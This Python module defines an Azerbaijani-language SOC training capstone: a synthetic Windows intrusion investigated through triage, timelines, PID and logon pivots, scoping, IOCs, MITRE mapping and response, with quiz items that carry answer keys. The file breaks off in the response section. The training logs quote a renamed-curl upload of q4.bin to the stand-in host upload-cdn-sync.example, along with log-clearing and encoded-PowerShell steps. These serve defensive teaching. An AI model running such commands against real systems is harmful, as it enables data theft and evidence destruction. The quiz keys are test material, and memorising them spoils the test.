"""Windows Event Logs, module 10: Windows SOC Capstone. The whole of WS-FIN-07 (W1, W5–W9) in one Event Viewer, the
method of a full host investigation (triage, timeline, pivots, scoping, IOCs and MITRE, severity, response) and the
ten-section incident report graded by the rubric in tracks.report. Synthetic data only; defensive analysis only."""
from __future__ import annotations

from app.training.labdata import cds_corp as corp
from app.training.tracks.build import L, Q, S, T, X
from app.training.tracks.engine import ReportSpec, Soc, TrackModule
from app.training.tracks.windows.ws_fin_07_capstone import WS_FIN_07_CAPSTONE

# ---------------------------------------------------------------- 1. Overview

OVERVIEW = L(
    "capstone-overview", "Capstone: bütün insident bir yerdə",
    "Doqquz modulda WS-FIN-07-ni, DC-01-i və SRV-FS-01-i ayrı-ayrı dilimlərlə araşdırdınız. Capstone-da isə real işdəki kimi: bir host, bütün loglar (346 hadisə), qarışıq qanuni və zərərli fəaliyyət. Məqsəd: hücumu əvvəldən sona bərpa etmək, əhatəsini müəyyən etmək və yekun insident hesabatını yazmaq.",
    [
        S("Tapşırıq",
          "18.11.2026, 10:40 UTC. WS-FIN-07 10:38-də EDR ilə şəbəkədən təcrid olunub, IR komandası bütün logları toplayıb. Sizdən gözlənilən:\n"
          "1. Praktiki lab: tam Event Viewer-də 10 sual (W1–W9 biliklərinin birləşməsi).\n"
          "2. SOC ssenarisi: əhatə, hesablar, ardıcıllıq və cavab qərarları.\n"
          "3. İnsident hesabatı: 10 bölmə, server tərəfində rubrika ilə qiymətləndirilir (keçid balı 70).\n"
          "Hesabat keçəndən sonra mentorun model hesabatı açılır; Windows track sertifikatı üçün bütün modullar, məcburi real-alət tapşırıqları və bu hesabat lazımdır.",
          "Bu, imtahan deyil, ilk real növbənizin simulyasiyasıdır: heç kim sizə hansı logu açacağınızı demir.",
          note="Event Viewer-də vaxtlar Bakı vaxtı ilə (UTC+4) göstərilir; \"Show times in UTC\" ilə dəyişə bilərsiniz. Hesabatda UTC yazın.", kind="tip"),
        S("Track xəritəsi: hansı modul nəyi öyrətdi",
          "Hər hücum mərhələsinin əsas sübutu:",
          "Tapmacanın parçaları: hər modul bir parçanı göstərdi, capstone onları birləşdirir.",
          table=[["Vaxt (UTC)", "Mərhələ", "Sübut", "Modul"],
                 ["08:50–08:51", "Phishing qoşması, makro → PowerShell", "4688/Sysmon 1 WINWORD → powershell -EncodedCommand, 4104", "W1, W5, W6"],
                 ["08:51–08:55", "Yükləmə, scheduled task, beaconing", "Sysmon 22/11, 4698, Sysmon 3", "W1, W7, W8"],
                 ["09:01–09:36", "Kəşfiyyat, spraying, Kerberos hücumları", "4688 net/nltest/setspn; SRV 4625/4624; DC 4771/4769", "W2–W5"],
                 ["10:04–10:07", "svc_backup ilə SMB və remoting, arxivləmə", "4688 net use, 4104 r.ps1, WinRM 6", "W5, W6"],
                 ["10:10–10:14", "Staging və exfiltration", "Sysmon 1/11/22/3/26, 4688 msedgeupd", "W7"],
                 ["10:16–10:17", "Persistence", "Sysmon 13, 4702, sc.exe 0x5", "W8"],
                 ["10:19–10:26", "İzlərin silinməsi", "wevtutil 0x5; SRV 1102/104/4719; 4104", "W9"]]),
        S("Qanuni fəaliyyət də var",
          "Real hostda zərərli hadisələr qanuni fonun içindədir. WS-FIN-07-də bunlar hücumun hissəsi DEYİL:\n"
          "• Outlook, Chrome, Notepad, Excel (a.karimova-nın gündəlik işi; Excel 09:03-də Finance paylaşımından fayl açır).\n"
          "• 09:08 CcmExec → PowerShell HardwareInventory.ps1 (SCCM inventarı, SYSTEM).\n"
          "• 09:30 MpCmdRun signature yeniləməsi, MsMpEng → lsass (Defender skanı).\n"
          "• 09:31 Edge updater xidməti (7045, SYSTEM, Program Files) və 10:12 Office update tapşırığı (4698, SYSTEM).\n"
          "• 08:38 OneDrive Run dəyəri (OneDrive.exe özü yazıb).\n"
          "Bunları hesabatda IOC kimi yazmaq səhvdir: rubrika belə \"yalançı IOC\"-lara görə bal çıxır.",
          "Cinayət yerində ev sahibinin barmaq izləri də var — onlar şübhəli deyil."),
    ],
    [
        Q("q1", "Capstone-da yekun insident hesabatı necə qiymətləndirilir?",
          ["Mentor əl ilə oxuyur", "Server tərəfində rubrika ilə: faktlar və struktur, keçid balı 70", "Yalnız uzunluğa görə", "Qiymətləndirilmir"], 1,
          "Rubrika avtomatik yoxlamadır və bunu səhifədə açıq deyir."),
        Q("q2", "Hansı hadisə hücumun hissəsi deyil?",
          ["08:51 WINWORD → powershell -EncodedCommand", "09:08 CcmExec → powershell HardwareInventory.ps1 (SYSTEM)", "10:11 msedgeupd.exe -T q4.bin", "10:16 reg add Run OneDriveUpdate"], 1,
          "SCCM inventar skripti qanuni idarəetmə fəaliyyətidir (W6)."),
        Q("q3", "Hesabatda vaxtları necə yazmaq lazımdır?",
          ["Bakı vaxtı ilə, qeydsiz", "UTC ilə (və bunu göstərərək)", "Yalnız saatı", "Fərq etməz"], 1,
          "Fərqli zonalardakı mənbələri birləşdirmək üçün UTC standartdır."),
        Q("q4", "Bu sətir hansı mərhələyə aiddir?",
          ["İlkin giriş", "Exfiltration (W7)", "Persistence", "Kəşfiyyat"], 1,
          "Adı dəyişdirilmiş curl ilə xarici serverə yükləmə.",
          context="10:11:52  4688  C:\\Users\\Public\\Libraries\\msedgeupd.exe\n          -s -T C:\\Users\\Public\\Libraries\\q4.bin https://upload-cdn-sync.example/u/7f3a"),
    ],
)

# ---------------------------------------------------------------- 2. Triage

TRIAGE = L(
    "first-hour", "İlk saat: triage, sübutun qorunması və toplama ardıcıllığı",
    "Ciddi insidentin ilk saatında edilən səhvlər sonra düzəldilmir: hostu söndürmək yaddaşı, logu \"təmizləmək\" sübutu, gecikmək isə məlumatı itirir. Ona görə L1/L2 analitik üçün qısa və aydın qaydalar var.",
    [
        S("Triage sualları",
          "Alerti açanda 5 dəqiqə ərzində cavab tapılmalı suallar:\n"
          "1. Nə? Hansı qayda, hansı hadisə (ID, mənbə)?\n"
          "2. Harada? Host, istifadəçi, şəbəkə seqmenti, kritiklik (DC, fayl serveri, maliyyə).\n"
          "3. Nə vaxt? İlk və son hadisə, davam edirmi?\n"
          "4. Doğrudurmu? Qanuni izah (tiket, IT skripti, yeniləmə) varmı?\n"
          "5. Yayılırmı? Eyni IOC/davranış başqa hostlarda varmı?\n"
          "Cavablar severity-ni və eskalasiyanı müəyyən edir.",
          "Təcili yardım həkiminin ilk baxışı: nəfəs alır? qanaxma var? huşu yerindədir? Diaqnoz sonra."),
        S("Sübutun qorunması",
          "• Hostu söndürməyin: yaddaşdakı implant, açıq şəbəkə bağlantıları, decrypt olunmuş məlumat itir. Bunun əvəzinə şəbəkədən təcrid edin (EDR isolation, switch port, VLAN).\n"
          "• Logları ixrac edin: wevtutil epl / Get-WinEvent → .evtx və ya CSV; SIEM-də sorğuların nəticələrini saxlayın.\n"
          "• Hash və vaxt: toplanan faylların SHA-256-sı və toplama vaxtı (chain of custody).\n"
          "• Heç vaxt zərərli faylı \"yoxlamaq üçün\" işə salmayın — yalnız statik analiz və sandbox komandası.\n"
          "• Hücumçuya xəbər verməyin: şübhəli hesaba e-poçt yazmaq, C2 domeninə brauzerdən daxil olmaq olmaz.",
          "Cinayət yerinə lent çəkilir, amma cəsəd yerindən tərpədilmir."),
        S("Volatility ardıcıllığı",
          "Ən tez itən məlumat birinci toplanır (RFC 3227):",
          "Əvvəl buz əriyənə qədər şəkil çəkirsən, sonra daş divarı ölçürsən.",
          table=[["Sıra", "Nə", "Niyə"],
                 ["1", "Yaddaş (RAM), proseslər, şəbəkə bağlantıları", "Söndürmə və ya restart ilə yox olur"],
                 ["2", "Müvəqqəti fayllar, prefetch, cari loglar", "Overwrite olunur, hücumçu silə bilər"],
                 ["3", "Disk (image), registry", "Daha dayanıqlıdır"],
                 ["4", "Mərkəzi loglar (SIEM, firewall, proxy)", "Saxlanma müddəti ilə məhdud"],
                 ["5", "Backup-lar, arxivlər", "Ən dayanıqlı"]],
          note="Bu ssenaridə IR komandası 10:38-də hostu təcrid etdi və 10:40-da logları topladı. Sizin işiniz bu loglardan nəticə çıxarmaqdır.", kind="soc"),
    ],
    [
        Q("q1", "Fəal implantı olan hostla ilk nə etmək lazımdır?",
          ["Söndürmək", "Şəbəkədən təcrid etmək (EDR isolation), yaddaşı və logları qorumaq", "Antivirusla silmək və işə davam etmək", "İstifadəçiyə parolu dəyişməsini demək"], 1,
          "Təcrid yayılmanı və C2-ni kəsir, sübutu saxlayır."),
        Q("q2", "Volatility ardıcıllığında birinci nə toplanır?", ["Disk image", "Yaddaş və şəbəkə bağlantıları", "Backup", "SIEM"], 1,
          "Ən tez itən məlumat birincidir."),
        Q("q3", "Analitik C2 domenini \"yoxlamaq üçün\" brauzerdə açmaq istəyir. Niyə olmaz?",
          ["Brauzer yavaşdır", "Hücumçu infrastrukturuna sorğu göndərir (xəbər verir, zərərli məzmun ala bilər); yalnız təhlükəsiz TI mənbələri istifadə olunur", "Domen mövcud deyil", "Olar"], 1,
          "Passiv TI və sandbox komandası; birbaşa əlaqə yox."),
    ],
)

# ---------------------------------------------------------------- 3. Timeline

TIMELINE = L(
    "timeline-building", "Zaman xəttinin qurulması",
    "Zaman xətti insident hesabatının onurğasıdır: hər hadisə bir sətir, UTC vaxtı, mənbə və nə baş verdiyi. Yaxşı zaman xətti \"nə oldu?\" sualına cavab verir və boşluqları (hələ bilinməyən hissələri) göstərir.",
    [
        S("Vaxtın normallaşdırılması",
          "• Windows XML-də SystemTime UTC-dir; Event Viewer onu hostun yerli vaxtı ilə göstərir (WS-FIN-07: UTC+4).\n"
          "• Sysmon UtcTime sahəsi UTC-dir; Linux syslog çox vaxt yerli vaxtdır; firewall/proxy öz zonasındadır.\n"
          "• Saat sürüşməsi: hostların saatı NTP ilə sinxron olmalıdır; fərq varsa (DC ilə 5 dəqiqədən çox Kerberos işləmir) qeyd edin.\n"
          "• Millisaniyələr eyni saniyədəki hadisələrin ardıcıllığını göstərir (4688 → Sysmon 1 → 4689).",
          "Müxtəlif ölkələrdən gələn məktubların tarixini bir saat qurşağına çevirməsən, kimin kimə cavab verdiyini bilməzsən.",
          code="Get-WinEvent -Path .\\Security.evtx | Select-Object @{n='UTC';e={$_.TimeCreated.ToUniversalTime().ToString('o')}}, Id, RecordId, ProviderName |\n  Export-Csv timeline.csv -NoTypeInformation"),
        S("Sətir formatı",
          "Bir sətir = bir hadisə:\n"
          "VAXT (UTC) — HOST — MƏNBƏ (log, Event ID) — NƏ BAŞ VERDİ — MITRE\n"
          "Qaydalar:\n"
          "• Xronoloji ardıcıllıq (rubrika ardıcıllığı yoxlayır).\n"
          "• Fakt və şərhi ayırın: \"4688: msedgeupd.exe -T q4.bin\" (fakt), \"exfiltration\" (şərh).\n"
          "• Çox sayda təkrar hadisəni birləşdirin: \"08:55–10:38 upd_sync.exe → 198.51.100.23:443, hər 60 s (Sysmon 3, ~100 hadisə)\".\n"
          "• Bilinməyənləri qeyd edin: \"08:51:09–08:54:58: upd_sync.exe ilk dəfə necə işə düşdü — logda yoxdur\".",
          "Gündəlik yazısı: \"08:51 — Word açıldı, PowerShell başladı\", \"necə hiss etdim\" yox."),
        S("Super timeline",
          "Bir neçə mənbəni (Security, Sysmon, PowerShell, DC, SRV-FS-01, firewall, proxy) bir cədvəldə birləşdirmək super timeline adlanır. Alətlər: Timeline Explorer, EvtxECmd, Plaso/log2timeline (IR komandası), SIEM.\n"
          "Bu insidentdə əsas mənbələr: WS-FIN-07 (bütün loglar), DC-01 Security (4768/4769/4771/4740), SRV-FS-01 (4625/4624/5140, PS/Operational, 1102/4719), mail gateway, proxy, firewall.",
          "Bir neçə kameranın görüntüsünü eyni saata görə yan-yana qoymaq.",
          note="Hesabatın timeline bölməsində ən azı 8–10 açar hadisə olmalıdır: ilkin giriş, yükləmə, persistence, kəşfiyyat, kredensial hücumları, lateral movement, toplama, exfiltration, persistence, izlərin silinməsi.", kind="soc"),
    ],
    [
        Q("q1", "Event Viewer-də 18.11.2026 14:11:52 görünür (UTC+4). Hesabatda nə yazılmalıdır?",
          ["14:11:52", "10:11:52 UTC", "18:11:52 UTC", "14:11 Bakı, UTC yox"], 1,
          "Yerli vaxtdan 4 saat çıxılır."),
        Q("q2", "Zaman xəttində təkrarlanan 100 beacon necə yazılmalıdır?",
          ["Hər birini ayrıca", "Bir sətirdə: interval, ilk və son vaxt, say, mənbə", "Ümumiyyətlə yazılmamalı", "Yalnız sonuncusu"], 1,
          "Oxunaqlılıq və tamlıq birlikdə."),
        Q("q3", "Bu iki sətrin hansı problemi var?",
          ["Heç bir problemi yoxdur", "Ardıcıllıq səhvdir: 10:16 persistence 10:11 exfiltration-dan sonra gəlməlidir", "Vaxt formatı səhvdir", "MITRE yoxdur"], 1,
          "Rubrika timeline-ın xronoloji olmasını yoxlayır.",
          context="10:16 UTC — Run\\OneDriveUpdate (Sysmon 13)\n10:11 UTC — msedgeupd.exe → upload-cdn-sync.example"),
    ],
)

# ---------------------------------------------------------------- 4. Pivots

PIVOTS = L(
    "correlation-keys", "Korrelyasiya açarları: PID, Logon ID, ProcessGuid",
    "Hadisələri bir-birinə bağlayan sahələr pivot (keçid) açarlarıdır. Bir hadisədən başlayıb həmin açarla bağlı bütün hadisələri tapmaq araşdırmanın əsas texnikasıdır.",
    [
        S("Açarlar",
          "W1–W9-da istifadə etdiyimiz açarlar:",
          "Bir şəxsiyyət vəsiqəsi nömrəsi ilə bütün sənədləri tapmaq.",
          table=[["Açar", "Harada", "Nəyi bağlayır"],
                 ["Process ID (hex 4688/4689, decimal Sysmon)", "4688 NewProcessId / ProcessId, Sysmon ProcessId, 4104 Execution ProcessID", "Prosesin başlanğıcı, uşaqları, şəbəkə, faylları, sonu"],
                 ["ProcessGuid", "Sysmon", "PID təkrar istifadə olunsa da unikal proses"],
                 ["Logon ID", "4624, 4672, 4688, 4689, 4634, 1102", "Bir logon sessiyasının bütün hərəkətləri"],
                 ["SID / hesab adı", "Hər yerdə", "Hesabın bütün hostlardakı fəaliyyəti"],
                 ["IP:port", "4624/4625, Sysmon 3, firewall", "Hostlar arası əlaqə"],
                 ["ScriptBlock ID", "4104", "Çox hissəli skriptin parçaları"],
                 ["Hash", "Sysmon 1/7/15", "Eyni faylın fərqli adları (curl.exe = msedgeupd.exe)"]]),
        S("PID: hex və decimal",
          "Security 4688/4689 PID-i hex göstərir (0x145C), Sysmon və PowerShell decimal (5212). Çevirmə: 0x145C = 1×4096 + 4×256 + 5×16 + 12 = 5212.\n"
          "Bu insidentdə 5212 (upd_sync.exe) bütün zərərli zəncirin anasıdır: discovery cmd-lər, net use, PowerShell-lər, copy, msedgeupd, persistence, wevtutil, 10:21 PowerShell. \"Creator Process ID = 0x145C\" filtri bütün implant fəaliyyətini bir siyahıda verir.\n"
          "Diqqət: PID-lər təkrar istifadə olunur — vaxt intervalını da yoxlayın (4688 → 4689).",
          "Eyni nömrəli maşın ayrı-ayrı günlərdə fərqli sahiblərə məxsus ola bilər: tarixi də yoxla.",
          code="[Convert]::ToInt32('145C', 16)      # 5212\n'0x{0:X}' -f 5212                  # 0x145C\nGet-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} |\n  Where-Object { $_.Properties[7].Value -eq 0x145C }   # ProcessId (creator)"),
        S("Pivot nümunəsi: bir sətirdən bütün hekayəyə",
          "Başlanğıc: SIEM alerti — WS-FIN-07-də msedgeupd.exe → 203.0.113.77:443.\n"
          "1. Sysmon 3 → ProcessId 8376 → Sysmon 1: Image msedgeupd.exe, OriginalFileName curl.exe, ParentProcessId 5212.\n"
          "2. 5212 → Sysmon 1 (08:54:58): upd_sync.exe, ParentImage svchost (Task Scheduler) → 4698 \\UpdSyncTask.\n"
          "3. upd_sync.exe faylı → Sysmon 11 (08:51:09): powershell 7996 yaradıb → 4104: yükləmə skripti → ana proses WINWORD.EXE → e-poçt qoşması.\n"
          "4. 5212-nin uşaqları → discovery, net use svc_backup, PowerShell remoting → SRV-FS-01 → DC-01 (Kerberoasting).\n"
          "Bir alertdən 30 dəqiqədə tam zəncir.",
          "Bir ip ucundan tutub bütün yumağı açmaq."),
    ],
    [
        Q("q1", "4688-də Creator Process ID 0x145C. Sysmon-da hansı ProcessId-ni axtarırsınız?", ["145", "5212", "0145", "1452"], 1,
          "0x145C = 5212."),
        Q("q2", "Bir logon sessiyasının bütün hadisələrini hansı sahə birləşdirir?", ["Process ID", "Logon ID", "Event ID", "Keywords"], 1,
          "4624-dəki Logon ID sonrakı 4672/4688/4634-də təkrarlanır."),
        Q("q3", "Bu iki hadisədən hansı nəticə çıxır?",
          ["Fərqli fayllardır", "msedgeupd.exe adı dəyişdirilmiş curl.exe-dir (eyni hash, OriginalFileName)", "curl zərərlidir", "Sysmon xətası"], 1,
          "Hash və OriginalFileName adın təqlid olunduğunu göstərir (T1036.003).",
          context="Sysmon 1  Image: C:\\Windows\\System32\\curl.exe          SHA256=AB12…\nSysmon 1  Image: C:\\Users\\Public\\Libraries\\msedgeupd.exe  SHA256=AB12…\n          OriginalFileName: curl.exe"),
    ],
)

# ---------------------------------------------------------------- 5. Scoping

SCOPING = L(
    "scoping", "Əhatə: bir hostdan bütün mühitə",
    "Bir host araşdırması bitəndə sual yaranır: hücumçu başqa harada olub? Əhatəni (scope) düzgün müəyyən etməmək ən təhlükəli səhvdir: bir hostu təmizləyib digərində qalan implantı unutmaq hücumçuya geri qayıtmağa imkan verir.",
    [
        S("Əhatə mənbələri",
          "WS-FIN-07-dən çıxan izlər:\n"
          "• Hesablar: a.karimova (sessiya), r.aliyev (spraying ilə tapılan parol), svc_backup (Kerberoasting ilə sındırılan parol), s.huseynli və t.mammadov (yalnız lockout).\n"
          "• Hostlar: SRV-FS-01 (SMB, WinRM, log silinməsi), DC-01 (Kerberos hücumları), lnx-app-02 (SSH deploy, cron), EXCH-01 (phishing məktubu — digər alıcılar?).\n"
          "• Xarici: cdn-update-sync.example / 198.51.100.23 (C2), upload-cdn-sync.example / 203.0.113.77 (exfil), cdslab-payroll.example (phishing göndərən).",
          "Oğrunun ayaq izləri: hansı otaqlara girib, hansı açarları götürüb, hansı qapıdan çıxıb."),
        S("Hunting sorğuları",
          "Hər IOC üçün bütün mühitdə axtarış:",
          "Bir oğrunun şəklini bütün postlara göndərmək.",
          table=[["Axtarış", "Mənbə", "Məqsəd"],
                 ["198.51.100.23, 203.0.113.77, *.cdn-update-sync.example", "Firewall, proxy, Sysmon 3/22", "Başqa implant varmı"],
                 ["upd_sync.exe / SHA-256", "Sysmon 1/11, EDR", "Fayl başqa hostlarda"],
                 ["\\UpdSyncTask, Run\\OneDriveUpdate", "4698/4702, Sysmon 13", "Persistence başqa hostlarda"],
                 ["svc_backup, r.aliyev logon-ları", "DC 4768/4769/4624, bütün hostlar", "Oğurlanmış kredensialların istifadəsi"],
                 ["Invoice_2026_11.docm, cdslab-payroll.example", "Mail gateway", "Digər alıcılar"],
                 ["1102, 104, 4719, 5001", "Bütün hostlar", "Başqa yerdə izlər silinibmi"]]),
        S("Əhatənin sənədləşdirilməsi",
          "Hesabatın \"Investigation Scope\" bölməsində:\n"
          "• Araşdırılan hostlar və zaman aralığı (08:30–10:40 UTC).\n"
          "• Mənbələr (loglar, SIEM, EDR).\n"
          "• Araşdırılmayan, amma araşdırılmalı olanlar (\"lnx-app-02 Linux komandasına ötürülüb\").\n"
          "• Məhdudiyyətlər (\"SRV-FS-01 Security logu 10:24-də təmizlənib; əvvəlki hadisələr SIEM-dən\").",
          "Xəritədə yoxlanılan və yoxlanılmayan ərazilər fərqli rənglə qeyd olunur.",
          note="Scope bölməsi rubrikada qısa olsa bal itirir (ən azı 60 simvol), amma əsl məqsəd növbəti komandaya nəyin qaldığını göstərməkdir.", kind="soc"),
    ],
    [
        Q("q1", "Hansı hesablar həqiqətən ələ keçirilib?",
          ["Yalnız a.karimova", "a.karimova (sessiya), r.aliyev və svc_backup (parollar)", "s.huseynli və t.mammadov", "Administrator"], 1,
          "s.huseynli və t.mammadov yalnız bloklanıb; Administrator-a brute force uğursuz olub."),
        Q("q2", "Niyə mail gateway-də Invoice_2026_11.docm axtarılmalıdır?",
          ["Faylı yenidən açmaq üçün", "Eyni məktubu alan digər istifadəçiləri və hostları tapmaq üçün", "Lazım deyil", "Mail serveri silmək üçün"], 1,
          "Phishing adətən bir neçə alıcıya göndərilir."),
        Q("q3", "Bu SIEM nəticəsi nə deməkdir?",
          ["Normaldır", "Əhatə genişdir: ikinci host da C2 ilə əlaqədədir, araşdırılmalı və təcrid edilməlidir", "Firewall xətası", "Yalnız WS-FIN-07"], 1,
          "Yeni host əhatəyə daxil edilir.",
          context="firewall | dst=198.51.100.23:443 | count by src\n10.20.30.47 (WS-FIN-07)  101\n10.20.30.45 (WS-FIN-05)    6"),
    ],
)

# ---------------------------------------------------------------- 6. IOCs and MITRE

IOCS = L(
    "iocs-mitre", "IOC-lar, yalançı IOC-lar və MITRE xəritələnməsi",
    "IOC (Indicator of Compromise) başqa yerdə axtarıla bilən konkret dəyərdir: IP, domen, URL, hash, fayl yolu, tapşırıq adı, registry dəyəri, hesab. MITRE ATT&CK xəritələnməsi isə davranışı ortaq dilə çevirir.",
    [
        S("Yaxşı IOC",
          "• Konkret və axtarıla bilən: \"upload-cdn-sync.example\", \"8250e08d…c0e\".\n"
          "• Tip göstərilib: domain, ip, sha256, file, scheduled_task, registry.\n"
          "• Defang edilmiş (təsadüfən kliklənməsin): cdn-update-sync[.]example, hxxp://.\n"
          "• Kontekst: \"C2, 08:55–10:38 beacon\".\n"
          "Yalançı IOC-lar: daxili qurban hostlar (10.20.10.40 — SRV-FS-01), qanuni sistem faylları (curl.exe, powershell.exe, wevtutil.exe), qanuni xidmətlər (edgeupdate, OneDrive.exe). Onları bloklamaq biznesi dayandırar.",
          "Axtarış elanında \"qara gödəkçəli kişi\" yox, \"sol əlində döymə, 1.85 boy\" yazılır.",
          code="domain  cdn-update-sync[.]example      C2 (HTTP 80 yükləmə, 443 beacon)\nip      198.51.100[.]23\ndomain  upload-cdn-sync[.]example      exfiltration\nip      203.0.113[.]77\nsha256  8250e08d431e23a713b29f212b708198cb4ba084ddfac1fe8a21412d11393c0e  upd_sync.exe\ntask    \\UpdSyncTask\nreg     HKCU\\...\\Run\\OneDriveUpdate"),
        S("MITRE xəritəsi",
          "Bu insidentin texnikaları:",
          "Hər hərəkətə beynəlxalq kod: hamı eyni dildə danışır.",
          table=[["Taktika", "Texnika", "Sübut"],
                 ["Initial Access", "T1566.001 Spearphishing Attachment", "Invoice_2026_11.docm, WINWORD → powershell"],
                 ["Execution", "T1059.001 PowerShell", "-EncodedCommand, IEX cradle"],
                 ["Persistence", "T1053.005, T1547.001", "\\UpdSyncTask; Run\\OneDriveUpdate"],
                 ["Defense Evasion", "T1036.003, T1562.010, T1070.001, T1562.002, T1562.001", "msedgeupd=curl; PS 2.0; 1102/104; 4719; 5001"],
                 ["Credential Access", "T1110.003, T1558.003", "Spraying; Kerberoasting"],
                 ["Discovery", "T1087.002, T1018", "net user/group, nltest, setspn"],
                 ["Lateral Movement", "T1021.002, T1021.006", "net use Backup$; WinRM"],
                 ["Collection", "T1560.001", "Compress-Archive fin_q4.zip"],
                 ["C2 / Exfiltration", "T1071.001, T1105, T1048.002", "Beacon 443; yükləmə; curl -T"]]),
        S("Uyğun olmayan texnikalar",
          "Rubrika uyğun olmayan texnikalara görə bal çıxır. Bu insidentdə OLMAYANLAR:\n"
          "• T1486 Data Encrypted for Impact — ransomware yoxdur.\n"
          "• T1190 Exploit Public-Facing Application — ilkin giriş phishing ilədir.\n"
          "• T1003.001 LSASS Memory — MsMpEng → lsass Defender skanıdır (W7), kredensiallar spraying/Kerberoasting ilə əldə edilib.\n"
          "• T1543.003 Windows Service — sc create uğursuz olub (0x5), xidmət yaradılmayıb.",
          "Diaqnozda olmayan xəstəliyi yazmaq müalicəni səhv istiqamətə yönəldir."),
    ],
    [
        Q("q1", "Hansı IOC-dur?", ["10.20.10.40 (SRV-FS-01)", "upload-cdn-sync.example", "C:\\Windows\\System32\\curl.exe", "MicrosoftEdgeUpdate.exe"], 1,
          "Qalanları daxili qurban host və qanuni fayllardır."),
        Q("q2", "sc create UpdSyncSvc 0x5 ilə bitib. T1543.003 hesabata daxil edilməlidirmi?",
          ["Bəli, əsas persistence", "Xeyr kimi: xidmət yaradılmayıb; cəhd kimi qeyd oluna bilər, amma uğurlu texnika deyil", "Bəli, 7045 var", "T1543.003 Kerberos-dur"], 1,
          "Uğursuz cəhd fərqli şəkildə sənədləşdirilir."),
        Q("q3", "Bu sətrə hansı texnika uyğundur?",
          ["T1059.001", "T1558.003 Kerberoasting", "T1110.001", "T1021.006"], 1,
          "RC4 servis biletləri bir mənbədən çoxlu SPN üçün.",
          context="DC-01 4769  r.aliyev  10.20.30.47  svc_sql, svc_report, svc_backup\n            TicketEncryptionType 0x17 (RC4)"),
    ],
)

# ---------------------------------------------------------------- 7. Severity and impact

SEVERITY = L(
    "severity-impact", "Severity və təsirin qiymətləndirilməsi",
    "Severity insidentin nə qədər ciddi olduğunu və nə qədər tez reaksiya tələb etdiyini göstərir. O, texniki təfərrüatdan yox, təsirdən (məlumat, sistemlər, biznes) və hücumçunun hazırkı imkanlarından asılıdır.",
    [
        S("Meyarlar",
          "Ümumi SOC matrisi:",
          "Yanğın siqnalında: tüstü (Low), bir otaq yanır (High), bina yanır və adamlar içəridədir (Critical).",
          table=[["Severity", "Nümunə", "Reaksiya"],
                 ["Low", "Bloklanmış phishing, uğursuz skan", "Növbə ərzində"],
                 ["Medium", "Bir hostda zərərli fayl, icra olunmayıb", "Saatlar"],
                 ["High", "İcra olunmuş implant, bir host, məlumat itkisi yox", "Dərhal, IR"],
                 ["Critical", "Lateral movement, privileged/servis hesabları, məlumat sızması, log silinməsi", "Dərhal, IR + rəhbərlik + hüquq"]]),
        S("Bu insident",
          "Critical, çünki:\n"
          "• Məlumat sızıb: Finance paylaşımından Q4 sənədləri (~431 MB) xarici serverə.\n"
          "• Üç hesab ələ keçirilib, o cümlədən fayl serverində admin olan servis hesabı.\n"
          "• Lateral movement: SRV-FS-01, cəhdlər DC-01 və lnx-app-02-yə.\n"
          "• Müdafiənin zəiflədilməsi: Defender söndürülüb, loglar silinib, audit söndürülüb.\n"
          "• Persistence aktiv qalıb (tapşırıq və Run).\n"
          "Səbəbi yazılmayan severity rubrikada yarım bal alır.",
          "Diaqnoz: \"ağır\" — çünki temperatur, təzyiq və analizlər belə deyir."),
        S("Biznes təsiri və bildirişlər",
          "• Məlumatın növü: maliyyə hesabatları (gizli), ola bilsin şəxsi məlumatlar → məlumatların qorunması üzrə məsul şəxs (DPO) və hüquq şöbəsi.\n"
          "• Tənzimləyici müddətlər (məs. GDPR-da 72 saat) — qərarı hüquq şöbəsi verir, SOC faktları təqdim edir.\n"
          "• Rəhbərlik: CISO-ya qısa, texniki olmayan xülasə.\n"
          "• Kommunikasiya kanalı: hücumçu e-poçtu oxuya bilərsə, insident müzakirəsi ayrı kanalda (out-of-band).",
          "Yanğından sonra sığorta şirkətinə, qonşulara və işçilərə fərqli məlumat verilir.",
          note="SOC analitiki hüquqi nəticə çıxarmır (\"GDPR pozuntusu var\"), faktları dəqiq yazır: nə, nə qədər, haraya, nə vaxt.", kind="warn"),
    ],
    [
        Q("q1", "Bu insidentin severity-si nədir?", ["Low", "Medium", "High", "Critical"], 3,
          "Məlumat sızması, servis hesabı, lateral movement, log silinməsi."),
        Q("q2", "Severity bölməsində nə yazılmalıdır?",
          ["Yalnız \"Critical\"", "Səviyyə və onu əsaslandıran faktlar (təsir, əhatə, hesablar, sızma)", "Yalnız MITRE", "Hücumçunun adı"], 1,
          "Əsaslandırma olmadan severity yarım bal alır."),
        Q("q3", "Rəhbərliyə hansı xülasə uyğundur?",
          ["\"4688 PID 0x145C 4104-də IEX işlədib\"", "\"Phishing ilə bir iş stansiyası ələ keçirilib, Q4 maliyyə sənədləri xarici serverə göndərilib; hesablar bloklanır, IR davam edir\"", "\"Heç nə olmayıb\"", "\"Loglar çoxdur\""], 1,
          "Qısa, təsir yönümlü, texniki olmayan dil."),
    ],
)

# ---------------------------------------------------------------- 8. Response

RESPONSE = L(
    "response-actions", "Cavab tədbirləri: containment, eradication, recovery",
    "Tövsiyə olunan tədbirlər konkret, ardıcıl və icra edilə bilən olmalıdır: \"təhlükəsizliyi artırın\" yox, \"svc_backup-ı söndürün və parolunu sıfırlayın\". Ardıcıllıq vacibdir: hücumçu xəbər tutub tədbirlərdən qabaq hərəkət etməsin.",
    [
        S("Mərhələlər (NIST SP 800-61)",
          "Bu insident üçün:",
          "Yanğını söndürmək, səbəbini aradan qaldırmaq, binanı bərpa etmək, sonra siqnalizasiyanı yaxşılaşdırmaq.",
          table=[["Mərhələ", "Tədbir"],
                 ["Containment", "WS-FIN-07 təcrid (edildi 10:38); C2 və exfil domen/IP-lərini firewall/proxy/DNS-də bloklamaq; svc_backup və r.aliyev-i söndürmək"],
                 ["Containment", "a.karimova sessiyalarını bitirmək, parolu sıfırlamaq; SRV-FS-01-də aktiv sessiyaları yoxlamaq"],
                 ["Eradication", "\\UpdSyncTask, Run\\OneDriveUpdate, upd_sync.exe və OneDriveUpdate.exe-ni silmək — daha yaxşısı WS-FIN-07-ni reimage"],
                 ["Eradication", "Kerberoast edilən bütün servis hesablarının (svc_sql, svc_report, svc_backup) parollarını uzun və təsadüfi etmək, AES-only"],
                 ["Recovery", "SRV-FS-01: Defender RTP + Tamper Protection, audit siyasəti (gpupdate /force), log ölçüləri; WS-FIN-07 reimage sonra monitorinq"],
                 ["Lessons learned", "Makroların bloklanması, PowerShell 2.0-ın silinməsi, serverlərdə Sysmon, Windows PowerShell logunun SIEM-ə göndərilməsi, servis hesabları üçün gMSA"]]),
